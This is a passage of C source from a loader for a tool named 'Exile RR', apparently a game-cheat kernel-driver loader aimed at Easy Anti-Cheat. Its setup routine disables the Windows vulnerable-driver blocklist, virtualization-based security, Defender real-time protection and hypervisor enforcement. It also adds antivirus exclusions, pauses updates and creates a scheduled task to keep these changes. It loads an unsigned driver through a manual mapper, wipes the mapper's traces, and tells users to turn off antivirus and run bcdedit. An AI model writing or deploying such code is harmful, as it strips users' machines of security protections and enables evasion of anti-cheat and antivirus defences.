    int asr = is_asr_blocking_drivers();
    int ac = ac_resident();
    log_msg("SecureBoot=%d  HVCI=%d  DMA=%d  Hypervisor=%d  CIPolicy=%d  ASR=%d  AC=%d\n",
        sb, hvci, dma_prot, hyper, cipol, asr, ac);

    /* Registry state before setup */
    log_msg("Pre-setup registry:\n");
    log_msg("  VulnerableDriverBlocklist=%d\n",
        get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\CI\\Policy",
                      "VulnerableDriverBlocklistEnable", -1));
    log_msg("  VBS=%d\n",
        get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
                      "EnableVirtualizationBasedSecurity", -1));
    log_msg("  DeviceGuard=%d\n",
        get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
                      "Enabled", -1));
    log_msg("  DefenderRT=%d\n",
        get_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
                      "DisableRealtimeMonitoring", -1));
    log_msg("  DefenderAS=%d\n",
        get_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender",
                      "DisableAntiSpyware", -1));

    /* Third-party AV */
    char av_name[64];
    if (detect_third_party_av(av_name, sizeof(av_name)))
        log_msg("Third-party AV: %s\n", av_name);
    else
        log_msg("Third-party AV: none detected\n");

    /* WebView2 + VC++ */
    log_msg("WebView2=%d  VCRedist=%d\n", check_webview2_runtime(), check_vcredist());

    int setup_changes = run_auto_setup();
    log_msg("setup: %d changes applied\n", setup_changes);

    /* Registry state after setup */
    log_msg("Post-setup registry:\n");
    log_msg("  VulnerableDriverBlocklist=%d\n",
        get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\CI\\Policy",
                      "VulnerableDriverBlocklistEnable", -1));
    log_msg("  VBS=%d\n",
        get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
                      "EnableVirtualizationBasedSecurity", -1));
    log_msg("  DefenderRT=%d\n",
        get_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
                      "DisableRealtimeMonitoring", -1));

    int dma = dma_prot;

    if (sb) {
        char msg[512];
        snprintf(msg, sizeof(msg),
            "Secure Boot is ON — this must be disabled in BIOS.\n\n"
            "1. Restart PC -> Enter BIOS (DEL/F2/F12)\n"
            "2. Disable Secure Boot -> Save & Exit\n"
            "%s",
            setup_changes > 0 ?
                "\nOther settings were fixed automatically.\n"
                "After disabling Secure Boot, reboot and try again." :
                "");
        log_msg("BLOCKED: Secure Boot is ON\n");
        log_close();
        MessageBoxA(NULL, msg, "Exile RR", MB_ICONERROR);
        return 0;
    }

    if (setup_changes > 0) {
        log_msg("setup: reboot required for %d changes\n", setup_changes);
        log_close();
        MessageBoxA(NULL,
            "First-time setup complete!\n\n"
            "Exile RR has configured your system for optimal compatibility.\n"
            "Please REBOOT your PC and launch again.\n\n"
            "Changes made:\n"
            "  - Disabled driver blocklist\n"
            "  - Disabled virtualization-based security\n"
            "  - Disabled Windows Defender real-time protection\n"
            "  - Disabled hypervisor enforcement\n"
            "  - Added antivirus exclusions\n"
            "  - Paused Windows Update (7 days)\n"
            "  - Created maintenance task to keep settings",
            "Exile RR — Setup", MB_ICONINFORMATION);
        return 0;
    }

    if (ac_resident()) {
        log_msg("WARNING: Anti-cheat is running, driver load may fail\n");
        MessageBoxA(NULL,
            "Easy Anti-Cheat is currently running.\n\n"
            "For best results:\n"
            "1. Close the game completely\n"
            "2. Reboot your PC\n"
            "3. Launch Exile RR BEFORE the game\n\n"
            "Attempting to load anyway...",
            "Exile RR — Warning", MB_ICONWARNING);
    }

    char sys_path[MAX_PATH];
    if (!extract_driver(sys_path, sizeof(sys_path))) {
        log_msg("FAIL: extract_driver failed\n");
        log_close();
        MessageBoxA(NULL,
            "Failed to extract driver.\n"
            "Your antivirus may have blocked it.\n\n"
            "Add ExileRR folder AND your %%TEMP%% folder\n"
            "to antivirus exclusions.\n\n"
            "See driver_load.log for details.",
            "Exile RR", MB_ICONERROR);
        return 0;
    }

    int scm_ok = try_scm_load(sys_path);
    log_msg("scm_ok=%d\n", scm_ok);

    int loaded = 0;
    if (scm_ok) {
        Sleep(500);
        if (device_exists()) {
            log_msg("device found after SCM load\n");
            loaded = 1;
        } else {
            log_msg("SCM reported success but device NOT found\n");
        }
    }

    if (!loaded && g_scm_start_error == 577) {
        log_msg("SCM error 577 (unsigned driver rejected), trying manual mapper\n");
        if (try_manual_map(sys_path)) {
            Sleep(2000);
            clean_mapper_traces();
            if (device_exists()) {
                log_msg("device found after manual map\n");
                loaded = 1;
            } else {
                log_msg("manual map ran but device NOT found\n");
            }
        }
    }

    if (!loaded && device_exists()) {
        log_msg("device found on retry\n");
        loaded = 1;
    }

    DWORD attr_after = GetFileAttributesA(sys_path);
    log_msg("sys file exists after load: %s\n", attr_after != INVALID_FILE_ATTRIBUTES ? "YES" : "NO (AV deleted?)");

    DeleteFileA(sys_path);

    if (loaded) {
        log_msg("SUCCESS: driver loaded\n");
        log_close();
        return 1;
    }

    log_msg("FAIL: driver did not load\n");
    log_msg("Hypervisor=%d  CIPolicy=%d\n", is_hypervisor(), ci_policy_exists());
    log_close();

    char msg[768];
    snprintf(msg, sizeof(msg),
        "Driver failed to load.\n\n"
        "Make sure you:\n"
        "  1. Run ExileRR.exe as Administrator\n"
        "  2. Disable any antivirus or add ExileRR to exclusions\n"
        "  3. Reboot if you force-closed ExileRR before\n"
        "%s%s"
        "\nSee driver_load.log for details.",
        is_hypervisor() ? "\n  [!] Hypervisor detected — run as admin:\n"
                          "      bcdedit /set hypervisorlaunchtype off\n"
                          "      Then reboot.\n" : "",
        ci_policy_exists() ? "\n  [!] Code Integrity policy found — your Windows\n"
                             "      has a CI policy blocking unsigned drivers.\n" : "");
    MessageBoxA(NULL, msg, "Exile RR", MB_ICONWARNING);
    return 0;
}
